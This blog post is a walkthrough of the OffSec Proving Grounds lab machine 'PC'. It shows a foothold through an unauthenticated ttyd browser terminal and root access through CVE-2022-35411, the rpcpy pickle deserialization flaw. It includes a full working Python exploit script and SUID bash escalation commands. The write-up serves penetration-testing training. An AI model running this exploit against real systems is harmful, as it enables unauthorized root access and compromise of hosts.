---
layout: post
title: "Offsec Proving Grounds - Pc Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-04
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, suid, cve]
img: ":2025-12-04-pc/Pasted-image-20251204162718.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# PC — Proving Grounds

**IP:** 192.168.170.210
**OS:** Ubuntu Linux
**Stack:** ttyd 1.7.3 / rpc.py (rpcpy library) / supervisor
**Vulnerability chain:** ttyd unauthenticated web terminal → low-priv shell as `user` → CVE-2022-35411 rpcpy pickle deserialization RCE on port 65432 → `chmod u+s /bin/bash` → SUID bash → root

---

## 1. Overview

PC is a two-step box built around two unusual services. Port 8000 runs ttyd — a tool that exposes a terminal in the browser with no authentication, landing immediately as a low-privileged user. From there, linpeas surfaces `/opt/rpc.py`, a Python RPC server running internally on port 65432 via supervisor. The installed version of the rpcpy library is vulnerable to CVE-2022-35411, a pickle deserialization flaw that allows unauthenticated RCE by sending a crafted payload to the `/sayhi` endpoint. The exploit sets the SUID bit on `/bin/bash`, and `bash -p` gives an effective root shell.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
rustscan -a 192.168.170.210 -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 8000 | HTTP | ttyd 1.7.3-a2312cb (libwebsockets 3.2.0) |

Only two open ports. Port 8000 is the attack surface.

### 2.2 Port 8000 — ttyd unauthenticated terminal

Browsing to `http://192.168.170.210:8000` loads a fully functional terminal in the browser — no login prompt. I was dropped into a shell as `user` with no credentials required.

ttyd is a legitimate tool for sharing terminals over the web, but exposing it without authentication gives any visitor direct command execution on the host.

---

## 3. Vulnerability Identification

### CVE-2022-35411 — rpcpy pickle deserialization RCE

I ran linpeas from the ttyd shell and found an unexpected file:

```
╔══════════╣ Unexpected in /opt (usually empty)
-rw-r--r-- 1 root root 625 Aug 25 2023 /opt/rpc.py
```

Reading `/opt/rpc.py` showed it imports from the `rpcpy` library and starts an ASGI server on port 65432:

```python
if __name__ == "__main__":
    uvicorn.run(app, interface="asgi3", port=65432)
```

Checking `/etc/supervisor/conf.d/` confirmed the service was running under supervisor (`rpc.conf` and `ttyd.conf`). A network check confirmed port 65432 was active locally.

CVE-2022-35411 affects rpcpy versions before 0.6.0. The library's `/sayhi` endpoint accepts a `serializer: pickle` header, which causes it to deserialize the POST body using Python's `pickle` module. Pickle deserialization is inherently unsafe — any class implementing `__reduce__` can execute arbitrary OS commands during deserialization. Because the rpcpy process runs as root, the injected command executes with root privileges.

---

## 4. Exploitation

### Step 1 — Confirm the RPC server is running internally

```bash
ss -tlnp | grep 65432
# LISTEN 0 128 127.0.0.1:65432
```

Port 65432 is bound to localhost only — it's only reachable from the box itself, which we already have access to via the ttyd shell.

### Step 2 — Write the pickle deserialization exploit

I created the exploit on the target:

```python
import requests
import pickle

HOST = "127.0.0.1:65432"
URL = f"http://{HOST}/sayhi"
HEADERS = {"serializer": "pickle"}

def generate_payload(cmd):
    class PickleRce(object):
        def __reduce__(self):
            import os
            return os.system, (cmd,)
    return pickle.dumps(PickleRce())

def exec_command(cmd):
    payload = generate_payload(cmd)
    requests.post(url=URL, data=payload, headers=HEADERS)

def main():
    exec_command('chmod u+s /bin/bash')

if __name__ == "__main__":
    main()
```

### Step 3 — Run the exploit and escalate

```bash
python3 expl.py
ls -alh /bin/bash
# -rwsr-xr-x 1 root root 1.2M Apr 18 2022 /bin/bash
/bin/bash -p -i
```

```
bash-5.0# id
uid=1000(user) gid=1000(user) euid=0(root) groups=1000(user)
```

**Why it works:** Python's `pickle` module is designed to serialize and restore arbitrary Python objects. When a class defines `__reduce__`, pickle calls whatever is returned during deserialization. By returning `(os.system, ("chmod u+s /bin/bash",))`, the deserialization step executes the shell command. The rpcpy library passes the raw POST body directly to `pickle.loads()` when the `serializer: pickle` header is set — no validation, no allow-list. The rpc.py process runs as root, so the `chmod` succeeds, and `bash -p` promotes the session to euid 0.

---

## 5. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
pc
root
64f4b2e9e3a7cd0adb363cad1206574d

3: ens160: inet 192.168.170.210/24
```

**local.txt:** not captured

---

## 6. What I Learned

**What worked:**
- Checking `/opt` immediately after linpeas flagged it as "unexpected" — the rpc.py file was the entire privesc path
- Confirming the service was actually running before attempting the exploit (`ss -tlnp` shows port 65432 bound to localhost)

**Key takeaway:**
ttyd exposed without authentication is an instant foothold — no exploitation required, just browse to port 8000. The rpcpy CVE is a good example of the class of vulnerabilities where deserialization happens without input validation: any endpoint that accepts a `Content-Type` or serializer header and passes it to `pickle.loads()` is vulnerable regardless of what the application logic does. Always check `/opt` and `/etc/supervisor/conf.d/` on Linux boxes — supervisor configs reveal what internal services are running and on which ports, even if those ports aren't exposed externally.

---

## 7. References

- CVE-2022-35411 — rpcpy pickle deserialization RCE
- EDB-50983 — rpcpy exploit PoC
- ttyd — unauthenticated browser terminal exposure
